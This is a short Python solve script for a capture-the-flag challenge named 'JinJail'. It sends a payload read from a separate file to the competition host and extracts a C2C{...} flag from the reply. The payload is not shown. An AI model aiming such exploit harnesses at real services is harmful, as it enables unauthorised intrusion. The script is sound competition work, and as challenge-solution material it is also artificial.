#!/usr/bin/env python3
import argparse
import re
import socket
from pathlib import Path


def recv_all(sock: socket.socket, timeout: float) -> str:
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            data = sock.recv(4096)
        except socket.timeout:
            break
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks).decode(errors="replace")


def main() -> None:
    parser = argparse.ArgumentParser(description="Exploit JinJail challenge")
    parser.add_argument("--host", default="challenges.1pc.tf", help="Target host")
    parser.add_argument("--port", type=int, default=42370, help="Target port")
    parser.add_argument(
        "--payload-file",
        default=str(Path(__file__).with_name("payload.txt")),
        help="Path to payload file",
    )
    parser.add_argument("--timeout", type=float, default=2.0, help="Socket timeout seconds")
    args = parser.parse_args()

    payload = Path(args.payload_file).read_text(encoding="utf-8").strip()

    with socket.create_connection((args.host, args.port), timeout=args.timeout) as sock:
        sock.sendall((payload + "\n").encode())
        response = recv_all(sock, args.timeout)

    print(response, end="" if response.endswith("\n") else "\n")

    match = re.search(r"C2C\{[^}\n]+\}", response)
    if match:
        print(f"[+] Flag: {match.group(0)}")
    else:
        print("[-] Flag not found in response")


if __name__ == "__main__":
    main()
